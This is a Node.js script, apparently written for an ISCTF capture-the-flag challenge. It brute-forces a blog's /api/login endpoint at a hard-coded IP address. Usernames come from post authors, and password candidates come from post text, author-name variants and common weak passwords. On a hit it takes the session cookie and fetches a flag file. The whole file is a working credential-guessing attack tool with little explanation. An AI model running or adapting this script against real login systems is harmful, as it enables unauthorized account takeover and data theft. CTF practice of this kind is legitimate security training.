// probe71: 以"作者名"当用户名 + 以"帖子正文"当口令 的登录矩阵
import http from 'node:http';
import fs from 'node:fs';

const HOST = '110.42.47.164';
const PORT = Number(process.argv[2] || 32073);
const posts = JSON.parse(fs.readFileSync('./_all_posts.json', 'utf8'));

const raw = (path, { method = 'GET', headers = {}, body = null, timeout = 8000 } = {}) =>
  new Promise((resolve) => {
    const req = http.request({ host: HOST, port: PORT, path, method, headers, timeout }, (res) => {
      let d = '';
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, h: res.headers }));
    });
    req.on('error', (e) => resolve({ status: 0, text: 'ERR:' + e.code, h: {} }));
    req.setTimeout(timeout, () => { req.destroy(); resolve({ status: 0, text: 'TIMEOUT', h: {} }); });
    if (body) req.write(body);
    req.end();
  });

const jpost = (p, obj) => raw(p, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(obj) });

const uniq = (a) => [...new Set(a)];
const authors = uniq(posts.map((p) => p.author));
const contents = uniq(posts.map((p) => p.content));

console.log(`authors(${authors.length}): ${authors.join(' ')}`);
console.log(`unique contents: ${contents.length}`);

// 口令候选：正文原文 / 首行 / 去标点 / 作者名 / 作者+年份 / 目录名等
const pw = new Set();
for (const c of contents) {
  pw.add(c);
  pw.add(c.split('\n')[0]);
  pw.add(c.replace(/[，。！？、；：""''（）\s]/g, ''));
  pw.add(c.trim());
}
for (const a of authors) {
  pw.add(a); pw.add(a + '2026'); pw.add(a + '2025'); pw.add(a + '123');
}
for (const t of ['2026', '2025', '碎碎念', 'suisuinian', 'blog2026', 'Blog2026', 'ISCTF', 'isctf', 'coinsheep', 'admin', 'password', 'Passw0rd!', '123456', '2026-01-01 00:00', '20260101', 'zhanzhu', '站主']) pw.add(t);
const pws = [...pw].filter((x) => typeof x === 'string' && x.length > 0 && x.length < 200);
console.log(`password candidates: ${pws.length}`);

const users = [...authors];
const meOf = async (sid) => (await raw('/api/me', { headers: { cookie: `sid=${sid}` } })).text.trim();

let tried = 0, hits = [];
for (const u of users) {
  for (const p of pws) {
    const r = await jpost('/api/login', { username: u, password: p });
    tried++;
    if (r.status === 200) {
      const sc = (r.h['set-cookie'] || []).join(';').match(/sid=([0-9a-f]+)/);
      const sid = sc ? sc[1] : null;
      const me = sid ? await meOf(sid) : '-';
      const cos = sid ? await raw('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: `sid=${sid}` } }) : { status: 0, text: '' };
      console.log(`\n*** HIT  user=${u}  pass=${JSON.stringify(p).slice(0, 60)}  me=${me}  cos=${cos.status}/${cos.text.length}`);
      hits.push({ u, p, me, cos: cos.status });
      if (cos.text.includes('ISCTF')) console.log('\n%%%% FLAG %%%%\n' + cos.text);
      break;
    } else if (r.status !== 401) {
      console.log(`  non-401: user=${u} pass=${JSON.stringify(p).slice(0, 40)} -> ${r.status} ${r.text.slice(0, 60)}`);
    }
  }
  process.stdout.write(`  ${u}: done\n`);
}
console.log(`\ntried ${tried}, hits ${hits.length}`);
